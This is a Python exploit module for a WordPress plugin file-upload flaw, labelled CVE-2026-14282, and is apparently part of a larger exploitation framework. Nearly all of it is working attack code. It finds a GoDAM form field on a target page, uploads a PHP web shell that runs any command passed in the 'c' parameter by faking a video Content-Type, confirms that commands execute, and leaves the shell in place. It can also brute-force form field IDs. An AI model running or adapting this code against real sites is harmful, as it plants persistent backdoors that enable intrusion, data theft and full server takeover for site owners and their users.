# function/cve_2026_14282.py
"""
CVE-2026-14282 — GoDAM WordPress Plugin <= 1.12.2
Unauthenticated File Upload -> RCE

Vulnerability:
    GoDAM registers a WPForms field (`godam_record`) whose upload handler
    (`save_video_file()`) is hooked into the public `wpforms_process_before_filter`
    action. It trusts the attacker-controlled Content-Type header, accepts a
    PHP file as long as the MIME starts with `video/`, and moves it into:
        /wp-content/uploads/godam/wpforms/
    That directory is web-served, so the uploaded PHP executes.

Attack:
    1. Fetch a page that contains a WPForms form with a `godam_record` field.
    2. Extract form_id and field_id(s) from the page HTML.
    3. POST multipart to that page:
         wpforms[fields][<field_id>] = shell.php (Content-Type: video/mp4)
         wpforms[id]                 = <form_id>
         wpforms[post_id]            = 0
         wpforms[submit]             = wpforms-submit
    4. GET /wp-content/uploads/godam/wpforms/<filename> -> marker present -> RCE.

PoC author: nullwhisper

Notes / changes vs. original PoC:
    - Original PoC calls sys.exit(1) on every failure; this returns errors
      so main.py can continue.
    - Filename is randomised by default (wpx_<rand>.php) to avoid clobbering;
      override with shell_name=.
    - verify_shell() now also checks for the 'GODAM-RCE' marker (payload
      includes it) and returns state exec/raw/none.
    - wpforms-error detection on a 200 response: a "200 OK" page that
      contains 'wpforms-error' is treated as an upload failure.
    - brute= kwarg: if field auto-detection fails, try field IDs 1..20.

Contract: exploit(target, **kwargs) -> dict
    success (bool)  -- uploaded OR rce
    rce     (bool)  -- ?c= output contains uid=/gid=
    details['shell_url'] -- URL of the uploaded shell (only if accessible)
"""

import re
import random
import string
from typing import List, Dict, Optional, Tuple
from urllib.parse import urlsplit, quote

try:
    import requests
    _HAS_REQUESTS = True
except ImportError:
    _HAS_REQUESTS = False

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


# ─── constants ───

VULN_ID   = "CVE-2026-14282"
VULN_NAME = "GoDAM Unauthenticated File Upload RCE"
DEFAULT_TIMEOUT = 30

UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0)"

PHP_MARKER = "GODAM-RCE"
PHP_SHELL = (
    '<?php echo "' + PHP_MARKER + '-".php_uname(); '
    'if(isset($_GET["c"])){system($_GET["c"]);} ?>'
).encode()

UPLOAD_DIR = "/wp-content/uploads/godam/wpforms/"

WP_FORMS_ERROR_MARKERS = (
    "wpforms-error",
    "wpforms-error-container",
    "error-container",
)


# ─── helpers ───

def _rand_name(n=8):
    return "wpx_" + "".join(random.choices(string.ascii_lowercase + string.digits, k=n)) + ".php"


def _normalize_target(target: str) -> Optional[str]:
    if not target:
        return None
    t = target.strip()
    if not t.startswith(("http://", "https://")):
        t = "https://" + t
    return t


def _detect_base(page_url: str) -> str:
    p = urlsplit(page_url)
    if not p.scheme or not p.netloc:
        return page_url
    return "%s://%s" % (p.scheme, p.netloc)


def _mk_session(timeout: int) -> requests.Session:
    if not _HAS_REQUESTS:
        raise RuntimeError("requests library not installed")
    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    s.verify = False
    s.request_timeout = timeout
    return s


# ─── form / field detection ───

def _find_godam_forms(s, page_url: str, timeout: int) -> Tuple[List[Dict], Optional[str]]:
    """Return (forms, error). Each form: {'form_id': str, 'field_ids': [str, ...]}."""
    try:
        r = s.get(page_url, timeout=timeout)
    except requests.RequestException as e:
        return [], "page fetch failed: %s" % e
    if r.status_code != 200:
        return [], "page http %d" % r.status_code

    html = r.text
    forms = []
    for form_match in re.finditer(
        r'<form[^>]*id="wpforms-form-(\d+)"[^>]*>.*?</form>', html, re.S
    ):
        form_html = form_match.group(0)
        form_id = form_match.group(1)
        # try 3 patterns for field id
        fields = re.findall(
            r'<div[^>]*data-field-id="(\d+)"[^>]*class="[^"]*wpforms-field-godam_record[^"]*"',
            form_html,
        )
        if not fields:
            fields = re.findall(
                r'class="[^"]*wpforms-field-godam_record[^"]*"[^>]*data-field-id="(\d+)"',
                form_html,
            )
        if not fields:
            fields = re.findall(
                r'wpforms-field-godam_record.*?data-field-id="(\d+)"',
                form_html, re.S,
            )
        if fields:
            forms.append({"form_id": form_id, "field_ids": fields})
    if not forms:
        return [], "no GoDAM form found on page"
    return forms, None


# ─── upload / verify ───

def _upload_shell(s, page_url: str, form_id: str, field_id: str,
                  filename: str, timeout: int) -> Tuple[int, str, bool]:
    """Return (status, body, wpforms_error)."""
    files = {
        "wpforms[fields][%s]" % field_id: (filename, PHP_SHELL, "video/mp4"),
    }
    data = {
        "wpforms[id]": form_id,
        "wpforms[post_id]": "0",
        "wpforms[submit]": "wpforms-submit",
    }
    try:
        r = s.post(page_url, data=data, files=files, timeout=timeout,
                   headers={"Referer": page_url}, allow_redirects=True)
    except requests.RequestException as e:
        return 0, "request error: %s" % e, False
    body = r.text or ""
    had_error = any(m in body for m in WP_FORMS_ERROR_MARKERS)
    return r.status_code, body, had_error


def _verify_shell(s, base: str, filename: str, timeout: int) -> Tuple[str, str]:
    """Return (state, info). state: 'exec' | 'raw' | 'none'."""
    url = base.rstrip("/") + UPLOAD_DIR + filename
    try:
        r = s.get(url, timeout=timeout)
    except requests.RequestException as e:
        return "none", "fetch error: %s" % e
    if r.status_code != 200:
        return "none", "http %d" % r.status_code
    body = r.content.decode("utf-8", errors="replace")
    if PHP_MARKER not in body:
        return "none", "marker missing"
    if "<?php" in body.lower():
        return "raw", "raw php (not parsed)"
    return "exec", "executed (marker present)"


def _exec_cmd(s, shell_url: str, cmd: str, timeout: int) -> Tuple[bool, Optional[str]]:
    try:
        r = s.get(shell_url, params={"c": cmd}, timeout=timeout)
    except requests.RequestException:
        return False, None
    if r.status_code != 200:
        return False, None
    body = r.content.decode("utf-8", errors="replace")
    if "uid=" in body.lower() and "gid=" in body.lower():
        return True, body.strip()[:400]
    return False, body.strip()[:200] if body.strip() else None


# ─── public entrypoint ───

def exploit(target, debug=False, cleanup=True, timeout=DEFAULT_TIMEOUT,
            base_url=None, form_id=None, field_id=None, shell_name=None,
            brute=False, cmd="id", **kwargs):
    """
    Run CVE-2026-14282 against a single target.

    Args:
        target:     page URL containing a WPForms form with a GoDAM field
        debug:      verbose logging
        cleanup:    no-op (payload has no self-delete)
        timeout:    per-request timeout
        base_url:   WordPress base URL (None = scheme+host from target)
        form_id:    WPForms form ID (None = auto-detect)
        field_id:   GoDAM field ID (None = auto-detect)
        shell_name: uploaded filename (None = random wpx_<rand>.php)
        brute:      if field auto-detect fails, try field IDs 1..20
        cmd:        command to run after RCE (default "id")

    Returns:
        dict with keys: success, rce, target, vuln, output, details, error
    """
    base_result = {
        "success": False, "rce": False,
        "target": target, "vuln": VULN_ID,
        "output": "", "details": {"shell_url": None, "uploaded": False},
        "error": None,
    }
    if not _HAS_REQUESTS:
        base_result["error"] = "requests library not installed (pip install requests)"
        return base_result

    page_url = _normalize_target(target)
    if not page_url:
        base_result["error"] = "invalid target"
        return base_result

    base = (base_url or _detect_base(page_url)).rstrip("/")
    filename = shell_name or _rand_name()
    shell_url_guess = base + UPLOAD_DIR + filename

    details = {"target": page_url, "base": base,
               "shell_url": None, "uploaded": False,
               "form_id": form_id, "field_id": None,
               "filename": filename, "command_output": None}
    rce = False
    error = None

    try:
        s = _mk_session(timeout)
    except Exception as e:
        details["error"] = "session init failed: %s" % e
        return {
            "success": False, "rce": False, "target": page_url,
            "vuln": VULN_ID, "output": "", "details": details,
            "error": details["error"],
        }

    try:
        # 1. detect form / field
        field_ids = [field_id] if field_id else []
        if not form_id or not field_ids:
            forms, ferr = _find_godam_forms(s, page_url, timeout)
            if debug:
                print("  [detect] forms=%s err=%s" % (forms, ferr))
            if forms:
                if not form_id:
                    form_id = forms[0]["form_id"]
                if not field_ids:
                    field_ids = forms[0]["field_ids"]
            elif brute and form_id:
                field_ids = [str(i) for i in range(1, 21)]
                if debug:
                    print("  [detect] brute field IDs 1..20")
            else:
                error = ferr or "no GoDAM form found"
                raise RuntimeError(error)
        details["form_id"] = form_id
        if not form_id:
            error = "could not determine form ID"
            raise RuntimeError(error)
        if not field_ids:
            error = "could not determine GoDAM field ID"
            raise RuntimeError(error)

        # 2. try each field id
        for fid in field_ids:
            if debug:
                print("  [upload] form=%s field=%s file=%s" % (form_id, fid, filename))
            status, body, had_error = _upload_shell(s, page_url, form_id, fid,
                                                    filename, timeout)
            if debug:
                print("  [upload] http=%s wpforms_error=%s" % (status, had_error))
            if status not in (200, 302):
                if debug:
                    print("  [upload] rejected (http %s)" % status)
                continue
            if had_error:
                if debug:
                    print("  [upload] wpforms error in body")
                continue

            state, info = _verify_shell(s, base, filename, timeout)
            details["field_id"] = fid
            if debug:
                print("  [verify] %s -> %s" % (shell_url_guess, state))
            if state == "none":
                continue
            details["uploaded"] = True
            details["shell_url"] = shell_url_guess
            if state == "raw":
                error = "shell uploaded but PHP not parsed (raw file)"
                raise RuntimeError(error)

            # 3. exec cmd
            rce_ok, out = _exec_cmd(s, shell_url_guess, cmd, timeout)
            details["command_output"] = out
            if rce_ok:
                rce = True
                if debug:
                    print("  [rce] confirmed: %s" % (out or "")[:80])
                break
            else:
                error = "shell accessible but exec failed"
                if debug:
                    print("  [rce] exec failed")

        if not details["uploaded"]:
            error = error or "upload failed on all field IDs tried"
    except RuntimeError as e:
        if not error:
            error = str(e)
    except Exception as e:
        error = "unexpected: %s" % e
    finally:
        try:
            s.close()
        except Exception:
            pass

    uploaded = bool(details["uploaded"])
    shell_url = details["shell_url"]
    success = bool(rce or uploaded)

    if rce:
        summary = "RCE confirmed: %s (cmd output: %s)" % (
            shell_url, (details.get("command_output") or "")[:80].replace("\n", " "),
        )
    elif uploaded:
        summary = "shell written at %s (exec not confirmed)" % shell_url
    elif error:
        summary = error
    else:
        summary = "not vulnerable"

    return {
        "success": success,
        "rce": bool(rce),
        "target": page_url,
        "vuln": VULN_ID,
        "output": summary,
        "details": {
            "shell_url": shell_url if uploaded else None,
            "uploaded": uploaded,
            "form_id": details.get("form_id"),
            "field_id": details.get("field_id"),
            "filename": filename,
            "command_output": details.get("command_output"),
            "notes": (
                "Shell is command-capable (system($_GET['c'])). "
                "After RCE, execute commands via ?c=<cmd>. "
                "Requires a page containing a WPForms form with a GoDAM field."
            ),
            "cleanup": "no-op (no self-delete in payload)",
        },
        "error": None if rce else error,
    }